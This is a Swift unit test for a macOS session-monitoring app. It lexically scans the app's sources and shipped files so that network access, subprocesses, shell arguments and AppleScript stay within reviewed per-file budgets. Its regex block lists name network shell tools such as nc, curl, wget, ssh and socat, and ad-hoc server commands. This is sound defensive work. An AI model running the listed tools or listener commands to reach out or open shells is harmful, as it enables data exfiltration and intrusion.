import DomainCore
import UpdateCheckKit
import XCTest

/// Second layer of the ADR-021 tripwire (`NetworkBoundarySweepTests` is the
/// first). The sweep allows a networking API per FILE; this layer pins WHAT a
/// file may do with it, so an allowed file cannot quietly grow a second,
/// outbound path:
///
/// - `NWConnection` exists only as the inbound, accepted connection (never
///   constructed), `NWListener` only bound through `requiredLocalEndpoint` to
///   127.0.0.1.
/// - `URLSession` has a count budget: one session, one request site, one
///   `URLRequest`, ephemeral configuration, no trust or ATS overrides.
/// - Remote content cannot enter through `Data/String/NSData(contentsOf:)` with
///   a `URL(string:)` URL, and `NSWorkspace.open` / `Link` may open only
///   system-settings links and the named browser links.
/// - Subprocesses are allowlisted per file with a count, and no network tool
///   or ad-hoc server (curl, wget, nc, ssh, scp, rsync, python -m http.server)
///   may be named. JavaScript embedded in Swift (the OpenCode plugin) and every
///   non-Swift file that ships are scanned for network use too.
/// - File-read discipline (R9): `followingSymlinks: true` has a count budget,
///   provider files under `SessionSourceKit` are read through `LocalFileSystem`
///   (`contents(atPath:)`, `String(contentsOfFile:)`, `Data(contentsOf:)`,
///   `NSData(contentsOfFile:)` and `FileHandle(forReadingFrom:/AtPath:)` are
///   banned elsewhere, with one reasoned, counted allowance), `"-c"`/`"-lc"`
///   shell arguments and AppleScript (`NSAppleScript`, `osascript`) each have
///   one allowed file.
///
/// Accepted residuals (lexical analysis, by design): a remote URL handed in as a
/// PARAMETER to `Data(contentsOf:)` is not traced (only `URL(string:)` bindings
/// within a short window and inline `URL(string:)` arguments are); a URL
/// assembled across a function boundary is flagged by the `NSWorkspace.open`
/// rule as untraceable but not by the `contentsOf:` rule; shell strings that come
/// from user configuration cannot be inspected.
///
/// Full-line comments are ignored: a comment cannot open a connection.
final class NetworkBoundaryPinningTests: XCTestCase {

    typealias SourceFile = (relative: String, text: String)

    // MARK: Allowances (each with a reason; a stale entry fails its own test)

    /// `Process()` call sites. A new one is a new subprocess and needs review.
    private static let processBudget: [String: (count: Int, reason: String)] = [
        "AppCore/OnboardingSelfTestService.swift": (1, "runs this app's own `aism self-test`"),
        "SessionSourceKit/ClaudeStatusLineBridge.swift": (1, "runs the user's existing Claude status-line command via zsh"),
        "SessionSourceKit/OpenSessionProcessLocator.swift": (1, "local process listing (ps/lsof) for session discovery"),
        "AISMCLI/main.swift": (1, "CLI runs a provider's own hook command for acceptance"),
        "AccessibilityKit/EditorCLIChannel.swift": (2, "asks an installed editor CLI to focus a window"),
        "InstallerKit/ProviderVersionDetector.swift": (1, "runs `<provider> --version`"),
        "AccessibilityKit/AppleScriptTerminalChannel.swift": (1, "osascript to select a Terminal tab"),
        "AppKitUI/AppDelegate.swift": (
            2,
            "`osascript` for catalog subcommand Terminal sign-ins (argv, no interpolation) and `open -a Terminal` fallback / TUI sign-in (ADR-021 A1), user initiated"
        ),
    ]

    /// `posix_spawn(` call sites, for a child that must lead its own process
    /// group so its whole tree can be ended (`Process` cannot set that). The
    /// `posix_spawnattr_*` and `posix_spawn_file_actions_*` helpers are allowed
    /// in these files only; `posix_spawnp` (a `PATH` search) never is.
    private static let spawnBudget: [String: (count: Int, reason: String)] = [
        "SessionSourceKit/QuotaChildProcess.swift": (
            1,
            "a provider CLI answers one quota question with its own credential: `codex app-server` `account/rateLimits/read` (ADR-021 amendment 2026-10-07) and Claude Code `get_usage` (amendment 2026-10-08); only inside a usage refresh, bounded timeout, the whole process group always terminated"
        ),
        "AccountKit/CLILoginRunner.swift": (
            1,
            "runs the provider's own login command on a pseudo-terminal in its own process group so cancel and timeout terminate the whole process tree (D-07)"
        ),
    ]

    /// `NSWorkspace.shared.open` call sites and the http(s) hosts each may open.
    private static let openBudget: [String: (count: Int, hosts: Set<String>, reason: String)] = [
        "AppKitUI/AppDelegate.swift": (3, [], "two System Settings panes and the support e-mail"),
        "AccessibilityKit/AXTrust.swift": (1, [], "Accessibility pane in System Settings"),
        "AppKitUI/OpenRouterSignInOpener.swift": (
            1, ["openrouter.ai"], "OpenRouter PKCE authorization page in the user's browser (ADR-021 amended decision 4)"
        ),
        "AppKitUI/SignInPageOpener.swift": (
            1,
            [
                "openrouter.ai", "platform.deepseek.com", "platform.kimi.ai",
                "console.mistral.ai", "docs.z.ai",
            ],
            "official API-key pages of the browser-first sign-in, route c, guarded by `UsageAccountCatalog.isDocumentedSignInPage` (ADR-021 amendment 2026-10-24)"
        ),
        "AppKitUI/UpdateCheckController.swift": (
            1,
            ["aisessionmonitor.yannik-h-huber.de"],
            "verified update download and release-notes pages opened in the user's browser, guarded by `UpdateCheckEndpoint.isAllowedBrowserURL` (ADR-027)"
        ),
    ]

    /// The one `mailto:` literal each file may open: the support e-mail
    /// (owner decision 2026-11-03). Opening it starts the user's mail program
    /// with a blank message; AISM sends nothing itself.
    private static let mailtoBudget: [String: String] = [
        "AppKitUI/AppDelegate.swift": "mailto:yannik_huber@gmx.de?subject=AISM%20Feedback"
    ]

    /// SwiftUI `Link(` sites (the browser opens them). Hosts are bound by the sweep.
    private static let linkBudget: [String: Int] = ["AppKitUI/SettingsControls.swift": 1]

    /// The one permitted use of the `openURL` environment action: `SettingsLink`
    /// installs `OpenURLAction { _ in willOpen(); return .systemAction }` so the
    /// settings window can hand the foreground to the browser before a key-page
    /// link opens. It must hand the SAME url back to the system (plain
    /// `.systemAction`), never open or redirect anything itself. Zero or one
    /// occurrence is fine; the use is optional.
    private static let openURLBudget: [String: Int] = ["AppKitUI/SettingsControls.swift": 1]

    private static let urlSessionBudget: [String: (sessions: Int, requests: Int, urlRequests: Int)] = [
        "AccountKit/AccountBalanceClient.swift": (1, 3, 3),
        "UpdateCheckKit/UpdateCheckClient.swift": (1, 1, 1),
    ]

    /// Non-Swift files that ship may name these hosts, only in these forms.
    private static let resourceHosts: [String: (hosts: Set<String>, reason: String)] = [
        "Resources/AISessionMonitor.entitlements": (["www.apple.com"], "plist DOCTYPE, never fetched"),
        "Resources/Info.plist": (["www.apple.com"], "plist DOCTYPE, never fetched"),
    ]

    private static let allowedEntitlements: Set<String> = [
        "com.apple.security.automation.apple-events"
    ]

    /// R9: `followingSymlinks: true` call sites. Transcript readers refuse a
    /// symlink as the last path component (O_NOFOLLOW); only the bounded
    /// small-file reader may follow one.
    private static let followSymlinksBudget: [String: (count: Int, reason: String)] = [
        "SessionSourceKit/LocalFileSystem.swift": (
            1,
            "`readSmallFile` (rosters, label indexes, quota file: small registry/config JSON that dotfile setups link) keeps following links as before; the OPENED descriptor is still fstat-checked as a regular file and the read is size-capped"
        )
    ]

    /// R9: `"-c"` / `"-lc"` argument literals. Only the status-line bridge
    /// runs a shell; lsof's `-c` is a command-name filter.
    private static let shellArgumentBudget: [String: (count: Int, reason: String)] = [
        "SessionSourceKit/ClaudeStatusLineBridge.swift": (
            1, "`zsh -lc <command>` runs the user's own, previously installed status-line command"
        ),
        "SessionSourceKit/OpenSessionProcessLocator.swift": (
            3, "`lsof -c codex|kimi` filters by command name; lsof is this file's only executable, no shell is involved"
        ),
    ]

    /// R9: AppleScript, osascript only: select a Terminal tab or launch a
    /// documented catalog subcommand login in Terminal via argv.
    private static let appleScriptBudget: [String: (count: Int, reason: String)] = [
        "AccessibilityKit/AppleScriptTerminalChannel.swift": (1, "osascript selects the Terminal tab of a resolved session window"),
        "AppKitUI/AppDelegate.swift": (
            1, "osascript runs a static catalog subcommand login in Terminal via argv (no interpolation, no secrets)"
        ),
    ]

    /// R9: the only file under SessionSourceKit that may open files directly.
    private static let fileReadOwner = "SessionSourceKit/LocalFileSystem.swift"

    /// R9: direct reads under SessionSourceKit outside `LocalFileSystem`, counted.
    /// P2.4 removed the last exception (`CodexQuotaFile.swift` now opens regular
    /// files via `openRegularFileForReading` with `O_NONBLOCK | O_NOFOLLOW` and
    /// bounded `read`).
    private static let directReadBudget: [String: (count: Int, reason: String)] = [:]

    private static let directRead =
        #"\bcontents\s*\(\s*atPath:|\b(?:String|NSString|NSData)\s*\(\s*contentsOfFile:|\b(?:Data|NSData|String)\s*\(\s*contentsOf:|\bFileHandle\s*\(\s*forReading(?:From|AtPath):"#

    // MARK: Parsing helpers

    /// Source with full-line comments blanked, line numbers preserved.
    private static func code(_ text: String) -> String {
        text.components(separatedBy: "\n").map {
            $0.trimmingCharacters(in: .whitespaces).hasPrefix("//") ? "" : $0
        }.joined(separator: "\n")
    }

    private static func regex(_ pattern: String) -> NSRegularExpression {
        try! NSRegularExpression(pattern: pattern)
    }

    private static func matches(_ pattern: String, in text: String) -> [NSTextCheckingResult] {
        regex(pattern).matches(in: text, range: NSRange(text.startIndex..., in: text))
    }

    private static func line(_ offset: Int, in text: String) -> Int {
        let ns = text as NSString
        return ns.substring(to: min(offset, ns.length)).filter { $0 == "\n" }.count + 1
    }

    private static func group(_ match: NSTextCheckingResult, _ index: Int, in text: String) -> String {
        guard match.range(at: index).location != NSNotFound else { return "" }
        return (text as NSString).substring(with: match.range(at: index))
    }

    // MARK: Swift rules

    static func swiftViolations(in files: [SourceFile]) -> [String] {
        var found: [String] = []
        for file in files {
            let text = code(file.text)
            func add(_ offset: Int, _ message: String) {
                found.append("\(file.relative):\(line(offset, in: text)): \(message)")
            }

            // R1: NWConnection is only ever the inbound, accepted connection.
            for m in matches(#"\bNWConnection\s*(\(|\.init)"#, in: text) {
                add(m.range.location, "NWConnection constructed (outbound connection)")
            }
            if ["OTLPKit/OTLPHTTPReceiver.swift", "AccountKit/OAuthLoopbackListener.swift"].contains(file.relative) {
                for (index, raw) in text.components(separatedBy: "\n").enumerated()
                where raw.contains("NWConnection") {
                    if !(raw.contains("func ") && raw.contains("connection: NWConnection")) {
                        found.append("\(file.relative):\(index + 1): NWConnection used other than as an accepted-connection parameter")
                    }
                }
            }

            // R2: NWListener only via requiredLocalEndpoint on 127.0.0.1.
            for m in matches(#"\bNWListener\s*\("#, in: text) {
                let tail = String(
                    text[
                        Range(NSRange(location: m.range.location, length: min(80, (text as NSString).length - m.range.location)), in: text)!
                    ])
                guard let bound = matches(#"^NWListener\(using:\s*(\w+)\)"#, in: tail).first else {
                    add(
                        m.range.location,
                        "NWListener created other than `NWListener(using: <parameters>)` (port-only init binds every interface)")
                    continue
                }
                let name = group(bound, 1, in: tail)
                let prefix = (text as NSString).substring(to: m.range.location)
                let pinned = matches(
                    "\\b\(name)\\.requiredLocalEndpoint\\s*=\\s*\\.hostPort\\(\\s*host:\\s*NWEndpoint\\.Host\\(\"127\\.0\\.0\\.1\"\\)",
                    in: prefix)
                if pinned.isEmpty {
                    add(
                        m.range.location,
                        "NWListener parameters `\(name)` are not pinned to requiredLocalEndpoint 127.0.0.1 before the listener is created")
                }
            }
            for m in matches(#"NWEndpoint\.Host\(\s*"([^"]*)"\s*\)"#, in: text) {
                let host = group(m, 1, in: text)
                if host != "127.0.0.1" { add(m.range.location, "NWEndpoint.Host(\"\(host)\") is not the loopback address") }
            }
            for m in matches(#"NWEndpoint\.Host\.(ipv4|ipv6|any)|\.requiredInterfaceType\s*=\s*\.wifi"#, in: text) {
                add(m.range.location, "non-literal or wildcard NWEndpoint host")
            }

            // R3: URLSession budget, ephemeral only, no trust or ATS overrides.
            let budget = urlSessionBudget[file.relative] ?? (0, 0, 0)
            let sessions = matches(#"\bURLSession\s*\("#, in: text)
            if sessions.count > budget.sessions {
                add(sessions[budget.sessions].range.location, "URLSession created \(sessions.count)x, budget \(budget.sessions)")
            }
            let requests = matches(
                #"\.(dataTask|uploadTask|downloadTask|webSocketTask|streamTask)\s*\(|\.(data|bytes|upload|download)\(\s*(for|from):"#,
                in: text)
            if requests.count > budget.requests {
                add(requests[budget.requests].range.location, "URLSession request executed \(requests.count)x, budget \(budget.requests)")
            }
            let urlRequests = matches(#"\bURLRequest\s*\("#, in: text)
            if urlRequests.count > budget.urlRequests {
                add(
                    urlRequests[budget.urlRequests].range.location, "URLRequest created \(urlRequests.count)x, budget \(budget.urlRequests)"
                )
            }
            for m in matches(#"\bURLSession\.shared\b|URLSessionConfiguration\.(default|background)"#, in: text) {
                add(m.range.location, "non-ephemeral URLSession configuration")
            }
            for m in matches(
                #"didReceive\s+challenge|\bSecTrust\w*|\bserverTrust\b|NSAllowsArbitraryLoads|NSAppTransportSecurity"#, in: text)
            {
                add(m.range.location, "certificate or ATS override")
            }

            // R4: remote content through contentsOf.
            for m in matches(
                #"\b(Data|String|NSData|NSString|NSDictionary|NSArray|NSMutableData)\s*\(\s*contentsOf:\s*URL\(string:"#, in: text)
            {
                add(m.range.location, "contentsOf with a URL(string:) URL (not a file URL)")
            }
            let bindings = matches(#"\b(?:let|var)\s+(\w+)\b[^=\{\n]*?(?:=|\{)\s*(?:try\?\s*)?URL\(\s*string:"#, in: text)
            for binding in bindings {
                let name = group(binding, 1, in: text)
                let start = binding.range.location
                let end = min((text as NSString).length, start + 900)
                let window = (text as NSString).substring(with: NSRange(location: start, length: end - start))
                // Only within a short distance: a name is reused for file URLs elsewhere.
                let limited = window.components(separatedBy: "\n").prefix(15).joined(separator: "\n")
                for use in matches(
                    "\\b(Data|String|NSData|NSString|NSDictionary|NSArray|NSMutableData)\\s*\\(\\s*contentsOf:\\s*\(name)\\b", in: limited)
                {
                    add(start + use.range.location, "contentsOf: \(name), which is bound from URL(string:) just above")
                }
            }

            // R5: what NSWorkspace / Link may open.
            let openCalls = matches(#"NSWorkspace\.shared\.open\(\s*([^)\n]+(?:\([^)\n]*\))?)"#, in: text)
            let openAllowance = openBudget[file.relative]
            if !openCalls.isEmpty, openAllowance == nil {
                add(openCalls[0].range.location, "NSWorkspace.open outside the browser-link allowlist")
            }
            if let allowance = openAllowance, openCalls.count > allowance.count {
                add(openCalls[allowance.count].range.location, "NSWorkspace.open used \(openCalls.count)x, budget \(allowance.count)")
            }
            for call in openCalls {
                let arg = group(call, 1, in: text).trimmingCharacters(in: .whitespaces)
                var literal: String?
                if arg.hasPrefix("URL(string:") {
                    literal = firstLiteral(in: text, from: call.range(at: 1).location)
                } else if let name = arg.split(whereSeparator: { !($0.isLetter || $0.isNumber || $0 == "_") }).first.map(String.init),
                    let bound = matches(
                        "\\b\(name)\\b[^=\\{\\n]*?(?:=|\\{)\\s*URL\\(\\s*string:", in: (text as NSString).substring(to: call.range.location)
                    ).last
                {
                    literal = firstLiteral(in: text, from: bound.range.location + bound.range.length - 1)
                } else if let name = arg.split(whereSeparator: { !($0.isLetter || $0.isNumber || $0 == "_") }).first.map(String.init),
                    matches(
                        "\\b\(name)\\b[^=\\{\\n]*?=\\s*OpenRouterPKCE\\.authorizationURL\\(\\s*base:\\s*Self\\.authorizationBase\\b",
                        in: (text as NSString).substring(to: call.range.location)
                    ).last != nil,
                    let base = matches(#"\bauthorizationBase\s*=\s*"#, in: text).first
                {
                    // The PKCE authorization URL (plan P1d): its scheme and host
                    // are those of the file's `authorizationBase` literal.
                    literal = firstLiteral(in: text, from: base.range.location + base.range.length)
                }
                if literal == nil,
                    let name = arg.split(whereSeparator: { !($0.isLetter || $0.isNumber || $0 == "_") }).first.map(String.init),
                    matches(
                        "guard\\s+UsageAccountCatalog\\.isDocumentedSignInPage\\(\\s*\(name)\\s*\\)\\s+else",
                        in: (text as NSString).substring(to: call.range.location)
                    ).last != nil,
                    let hosts = openAllowance?.hosts, hosts == UsageAccountCatalog.signInPageHosts
                {
                    // The key-page route (ADR-021 amendment 2026-10-24): the
                    // page is one of the catalog's documented https pages, and
                    // the budget here names the same hosts, reviewed by hand.
                    continue
                }
                if literal == nil,
                    let name = arg.split(whereSeparator: { !($0.isLetter || $0.isNumber || $0 == "_") }).first.map(String.init),
                    matches(
                        "guard\\s+UpdateCheckEndpoint\\.isAllowedBrowserURL\\(\\s*\(name)\\s*\\)\\s+else",
                        in: (text as NSString).substring(to: call.range.location)
                    ).last != nil,
                    let hosts = openAllowance?.hosts, hosts == [UpdateCheckEndpoint.allowedHost]
                {
                    // Verified update download and release-notes links
                    // (ADR-027): guarded by `UpdateCheckEndpoint.isAllowedBrowserURL`
                    // and pinned to the single update host.
                    continue
                }
                guard let literal else {
                    add(call.range.location, "NSWorkspace.open argument `\(arg)` is not traceable to a URL literal")
                    continue
                }
                if literal.contains("\\(") {
                    add(call.range.location, "NSWorkspace.open URL is built dynamically: \(literal)")
                } else if literal.hasPrefix("x-apple.systempreferences:") {
                    continue
                } else if literal.hasPrefix("mailto:"), mailtoBudget[file.relative] == literal {
                    continue
                } else if let host = URL(string: literal)?.host?.lowercased(),
                    literal.hasPrefix("https://"),
                    openAllowance?.hosts.contains(host) == true
                {
                    continue
                } else {
                    add(call.range.location, "NSWorkspace.open opens \(literal), not a system-settings link or an allowlisted https host")
                }
            }
            for m in matches(#"\bopenApplication\s*\(|\bNSWorkspace\s*\(\s*\)|\bLSOpen\w*|\bLSLaunch\w*"#, in: text) {
                add(m.range.location, "launch API that bypasses the NSWorkspace.shared.open pin")
            }
            for binding in matches(#"\b(?:let|var)\s+(\w+)\b[^=\n]*=\s*NSWorkspace\.shared\s*$"#, in: text)
                + matches(#"\b(?:let|var)\s+(\w+)\b[^=\n]*=\s*NSWorkspace\.shared\b(?!\.)"#, in: text)
            {
                let name = group(binding, 1, in: text)
                for use in matches("\\b\(name)\\.open\\(", in: text) {
                    add(use.range.location, "stored NSWorkspace `\(name)` used to open (escapes the open pin)")
                }
            }
            for m in matches(#"(?<![A-Za-z])Link\s*\("#, in: text) {
                let allowed = linkBudget[file.relative] ?? 0
                if matches(#"(?<![A-Za-z])Link\s*\("#, in: text).count > allowed {
                    add(m.range.location, "SwiftUI Link outside the budget")
                    break
                }
            }
            for m in matches(#"@Environment\(\\\.openURL\)"#, in: text) {
                add(m.range.location, "reads the openURL action to open URLs itself")
            }
            let openURLUses = matches(#"\bopenURL\b"#, in: text)
            let openURLAllowed = openURLBudget[file.relative] ?? 0
            if openURLUses.count > openURLAllowed {
                add(openURLUses[openURLAllowed].range.location, "openURL environment action outside its budget (\(openURLAllowed))")
            }
            let actions = matches(#"\bOpenURLAction\s*\{"#, in: text)
            if actions.count > openURLAllowed {
                add(actions[openURLAllowed].range.location, "OpenURLAction outside its budget (\(openURLAllowed))")
            }
            for action in actions where openURLAllowed > 0 {
                let ns = text as NSString
                let end = min(ns.length, action.range.location + 400)
                let body =
                    ns.substring(with: NSRange(location: action.range.location, length: end - action.range.location))
                    .components(separatedBy: "\n}").first ?? ""
                let closure = body.components(separatedBy: "})").first ?? body
                if closure.range(of: #"return\s+\.systemAction\s*$"#, options: [.regularExpression]) == nil,
                    closure.range(of: #"return\s+\.systemAction\b(?!\()"#, options: .regularExpression) == nil
                {
                    add(action.range.location, "OpenURLAction must end in plain `.systemAction`")
                }
                for forbidden in [".handled", ".discarded", ".systemAction(", "NSWorkspace", "URLSession"]
                where closure.contains(forbidden) {
                    add(
                        action.range.location,
                        "OpenURLAction closure uses \(forbidden): it must only call willOpen() and return .systemAction")
                }
            }

            // R6: subprocesses and network tools.
            let processes = matches(#"\bProcess\s*\(\s*\)"#, in: text)
            let allowedProcesses = processBudget[file.relative]?.count ?? 0
            if processes.count > allowedProcesses {
                add(
                    processes[allowedProcesses].range.location,
                    "Process() used \(processes.count)x, budget \(allowedProcesses): a new subprocess needs review")
            }
            let allowedSpawns = spawnBudget[file.relative]?.count ?? 0
            let spawns = matches(#"\bposix_spawn\s*\("#, in: text)
            if spawns.count > allowedSpawns {
                add(
                    spawns[allowedSpawns].range.location,
                    "posix_spawn used \(spawns.count)x, budget \(allowedSpawns): a new subprocess needs review")
            }
            for m in matches(#"\bNSTask\b|\bposix_spawn\w*|\bexecv\w*\(|\bexecl\w*\(|\bpopen\s*\(|(?<![\.\w])system\s*\("#, in: text) {
                let name = (text as NSString).substring(with: m.range)
                if allowedSpawns > 0,
                    name == "posix_spawn" || name.hasPrefix("posix_spawnattr_")
                        || name.hasPrefix("posix_spawn_file_actions_")
                {
                    continue
                }
                add(m.range.location, "process or shell API outside Process()")
            }
            for m in matches(
                #""(?:[^"\s]*/)?(nc|ncat|netcat|ssh|scp|sftp|rsync|telnet|ftp|socat|nmap|openssl|curl|wget|python3?|ruby|perl|node|deno|bun)""#,
                in: text)
            {
                add(m.range.location, "network tool or interpreter named as an executable: \(group(m, 0, in: text))")
            }
            // Tool names as WORDS inside shell command strings and Process argument arrays.
            let toolWord = regex(#"\b(nc|ncat|netcat|ssh|scp|sftp|rsync|telnet|socat|nmap|curl|wget)\b"#)
            func reportToolWords(in fragment: String, at base: Int) {
                for lit in matches(#""((?:[^"\\\n]|\\.)*)""#, in: fragment) {
                    let value = group(lit, 1, in: fragment)
                    if let hit = toolWord.firstMatch(in: value, range: NSRange(value.startIndex..., in: value)) {
                        add(
                            base + lit.range.location,
                            "network tool `\((value as NSString).substring(with: hit.range))` inside a process argument or shell command string"
                        )
                    }
                }
            }
            for arr in matches(#"\[[^\[\]\n]*\]"#, in: text) {
                let fragment = group(arr, 0, in: text)
                if fragment.range(of: #""-[a-z]*c""#, options: .regularExpression) != nil {
                    reportToolWords(in: fragment, at: arr.range.location)
                }
            }
            for assign in matches(#"\barguments\s*=[^\n]*"#, in: text) {
                reportToolWords(in: group(assign, 0, in: text), at: assign.range.location)
            }
            for shell in matches(#""[^"\n]*\b(?:sh|bash|zsh|dash)\s+-[a-z]*c\b[^"\n]*""#, in: text) {
                reportToolWords(in: group(shell, 0, in: text), at: shell.range.location)
            }
            for m in matches(#"http\.server|SimpleHTTPServer|python3?\s+-m\s+http|\bnc\s+-[a-z]*l"#, in: text) {
                add(m.range.location, "ad-hoc server command")
            }

            // R7: JavaScript carried in Swift strings (the OpenCode plugin).
            for m in matches(
                #"XMLHttpRequest|\bWebSocket\b|node:(http|https|net|dgram|tls|dns|http2)|require\(\s*["'](http|https|net|dgram|tls|dns)|\bnet\.connect|\bhttps?\.(request|get)\(|\bBun\.|\bDeno\.|\bexecSync\b|\bexecFileSync\b"#,
                in: text)
            {
                add(m.range.location, "network or runtime API in script text")
            }
            for m in matches(#"child_process"#, in: text) where file.relative != "InstallerKit/OpenCodePluginInstaller.swift" {
                add(m.range.location, "child_process outside the OpenCode plugin")
            }
            for m in matches(#"\bspawnSync\s*\(\s*(\w+)"#, in: text) where group(m, 1, in: text) != "AISM_RELAY" {
                add(m.range.location, "spawnSync of something other than the relay: \(group(m, 1, in: text))")
            }
            for m in matches(#"\bspawn(Sync)?\s*\(\s*["']"#, in: text) {
                add(m.range.location, "spawn of a literal command in script text")
            }
            var inTriple = false
            for (index, raw) in text.components(separatedBy: "\n").enumerated() {
                let toggles = raw.components(separatedBy: "\"\"\"").count - 1
                if inTriple || toggles > 0, raw.range(of: #"\bfetch\s*\("#, options: .regularExpression) != nil {
                    found.append("\(file.relative):\(index + 1): fetch( in an embedded script")
                }
                if toggles % 2 == 1 { inTriple.toggle() }
            }

            // R9: file-read discipline, shells and AppleScript.
            let follows = matches(#"followingSymlinks:\s*(?:Bool\s*=\s*)?true\b"#, in: text)
            let allowedFollows = followSymlinksBudget[file.relative]?.count ?? 0
            if follows.count > allowedFollows {
                add(
                    follows[allowedFollows].range.location,
                    "followingSymlinks: true used \(follows.count)x, budget \(allowedFollows): following links needs review")
            }
            if file.relative.hasPrefix("SessionSourceKit/"), file.relative != fileReadOwner {
                let reads = matches(directRead, in: text)
                let allowedReads = directReadBudget[file.relative]?.count ?? 0
                if reads.count > allowedReads {
                    add(
                        reads[allowedReads].range.location,
                        "unbounded file read outside LocalFileSystem: \(group(reads[allowedReads], 0, in: text)) (\(reads.count)x, budget \(allowedReads))"
                    )
                }
            }
            let shellArguments = matches(#""-l?c""#, in: text)
            let allowedShellArguments = shellArgumentBudget[file.relative]?.count ?? 0
            if shellArguments.count > allowedShellArguments {
                add(
                    shellArguments[allowedShellArguments].range.location,
                    "shell argument \(group(shellArguments[allowedShellArguments], 0, in: text)) used \(shellArguments.count)x, budget \(allowedShellArguments)"
                )
            }
            let scripts = matches(#"\bNSAppleScript\s*\(|osascript"#, in: text)
            let allowedScripts = appleScriptBudget[file.relative]?.count ?? 0
            if scripts.count > allowedScripts {
                add(
                    scripts[allowedScripts].range.location,
                    "AppleScript (NSAppleScript/osascript) used \(scripts.count)x, budget \(allowedScripts)")
            }
        }
        return found
    }

    /// The first string literal at or after `offset`, without its quotes.
    private static func firstLiteral(in text: String, from offset: Int) -> String? {
        let ns = text as NSString
        let end = min(ns.length, offset + 240)
        let slice = ns.substring(with: NSRange(location: offset, length: end - offset))
        guard let m = matches(#""([^"\n]*)""#, in: slice).first else { return nil }
        return group(m, 1, in: slice)
    }

    // MARK: Non-Swift product files

    /// Text rules for a file that ships but is not Swift.
    static func resourceViolations(in files: [SourceFile]) -> [String] {
        var found: [String] = []
        let tokens =
            #"\bfetch\s*\(|XMLHttpRequest|\bWebSocket\b|\bcurl\b|\bwget\b|(?<![\w.])(nc|ssh|scp|sftp|telnet|socat)\s+[-\w./:@]|\brsync\b|node:(http|https|net|dgram|tls|dns)|require\(\s*["'](http|https|net)|NSAppTransportSecurity|NSAllowsArbitraryLoads|<script|http\.server|child_process"#
        for file in files {
            let allowance = resourceHosts[file.relative]
            for (index, raw) in file.text.components(separatedBy: "\n").enumerated() {
                let place = "\(file.relative):\(index + 1)"
                let whole = NSRange(raw.startIndex..., in: raw)
                for m in matches(#"https?://([^/\s"'\\:?#\)>\]]+)"#, in: raw) {
                    let host = (raw as NSString).substring(with: m.range(at: 1)).lowercased()
                    let doctype = raw.contains("<!DOCTYPE plist")
                    let permitted =
                        allowance?.hosts.contains(host) == true
                        && (host != "www.apple.com" || doctype)
                    if !permitted { found.append("\(place): URL literal for host \(host) outside the allowlist") }
                }
                if regex(tokens).firstMatch(in: raw, range: whole) != nil {
                    found.append("\(place): network or script construct in a shipped file")
                }
            }
        }
        return found
    }

    // MARK: Real tree

    private var repo: URL {
        URL(fileURLWithPath: #filePath)
            .deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
    }

    private func swiftFiles() throws -> [SourceFile] {
        let root = repo.appendingPathComponent("Sources").standardizedFileURL
        guard let walker = FileManager.default.enumerator(at: root, includingPropertiesForKeys: nil) else {
            XCTFail("cannot enumerate Sources"); return []
        }
        var files: [SourceFile] = []
        for case let url as URL in walker where url.pathExtension == "swift" {
            files.append(
                (
                    String(url.standardizedFileURL.path.dropFirst(root.path.count + 1)),
                    try String(contentsOf: url, encoding: .utf8)
                ))
        }
        return files.sorted { $0.relative < $1.relative }
    }

    private static let binaryExtensions: Set<String> = [
        "png", "icns", "jpg", "jpeg", "gif", "pdf", "otf", "ttf", "ico", "car", "heic", "tiff",
    ]

    /// Every non-Swift file that goes into the app: the AppKitUI resource
    /// bundle (and anything else under Sources), the top-level Resources
    /// directory, and the verifier script copied beside the package.
    private func shippedFiles() throws -> [SourceFile] {
        var files: [SourceFile] = []
        func collect(_ base: URL, prefix: String, skipSwift: Bool) throws {
            guard let walker = FileManager.default.enumerator(at: base, includingPropertiesForKeys: nil) else { return }
            for case let url as URL in walker {
                var isDirectory: ObjCBool = false
                FileManager.default.fileExists(atPath: url.path, isDirectory: &isDirectory)
                guard !isDirectory.boolValue,
                    !Self.binaryExtensions.contains(url.pathExtension.lowercased()),
                    !(skipSwift && url.pathExtension == "swift")
                else { continue }
                let relative = prefix + String(url.standardizedFileURL.path.dropFirst(base.standardizedFileURL.path.count + 1))
                files.append((relative, try String(contentsOf: url, encoding: .utf8)))
            }
        }
        try collect(repo.appendingPathComponent("Sources"), prefix: "Sources/", skipSwift: true)
        try collect(repo.appendingPathComponent("Resources"), prefix: "Resources/", skipSwift: false)
        let verifier = repo.appendingPathComponent("scripts/verify-installed-build.sh")
        files.append(("scripts/verify-installed-build.sh", try String(contentsOf: verifier, encoding: .utf8)))
        return files.sorted { $0.relative < $1.relative }
    }

    func testRealSourcesRespectTheNetworkPins() throws {
        let files = try swiftFiles()
        XCTAssertGreaterThan(files.count, 100)
        XCTAssertEqual(Self.swiftViolations(in: files), [])
    }

    func testRealShippedNonSwiftFilesCarryNoNetworkUse() throws {
        let files = try shippedFiles()
        let names = Set(files.map(\.relative))
        for expected in [
            "Resources/Info.plist", "Resources/AISessionMonitor.entitlements",
            "Sources/AppKitUI/Resources/de.lproj/Localizable.strings",
            "Sources/AppKitUI/Resources/Base.lproj/Localizable.strings",
            "Sources/AppKitUI/Resources/Legal/Datenschutzinformationen.md",
            "scripts/verify-installed-build.sh",
        ] {
            XCTAssertTrue(names.contains(expected), "the sweep no longer sees \(expected)")
        }
        XCTAssertEqual(Self.resourceViolations(in: files), [])
    }

    /// A new resource directory or a new script copied into the package would
    /// ship files this sweep does not enumerate.
    func testNothingShipsOutsideTheScannedLocations() throws {
        let manifest = try String(contentsOf: repo.appendingPathComponent("Package.swift"), encoding: .utf8)
        let declared = Self.matches(#"resources:\s*\[([^\]]*)\]"#, in: manifest)
            .map { Self.group($0, 1, in: manifest).trimmingCharacters(in: .whitespacesAndNewlines) }
        XCTAssertEqual(
            declared, [#".process("Resources")"#],
            "a resource declaration other than .process(\"Resources\") ships files the sweep may not read")
        XCTAssertEqual(Self.matches(#"\.(copy|embedInCode)\("#, in: manifest).count, 0)

        let packaging = try String(contentsOf: repo.appendingPathComponent("scripts/package-app.sh"), encoding: .utf8)
        let copiedScripts = Set(
            Self.matches(#"\bcp\s+(?:-\w+\s+)*(scripts/[^\s"]+)"#, in: packaging)
                .map { Self.group($0, 1, in: packaging) })
        XCTAssertEqual(copiedScripts, ["scripts/verify-installed-build.sh"])
    }

    func testEntitlementsAreExactlyTheReviewedSet() throws {
        let text = try String(contentsOf: repo.appendingPathComponent("Resources/AISessionMonitor.entitlements"), encoding: .utf8)
        let keys = Set(Self.matches(#"<key>([^<]+)</key>"#, in: text).map { Self.group($0, 1, in: text) })
        XCTAssertEqual(
            keys, Self.allowedEntitlements,
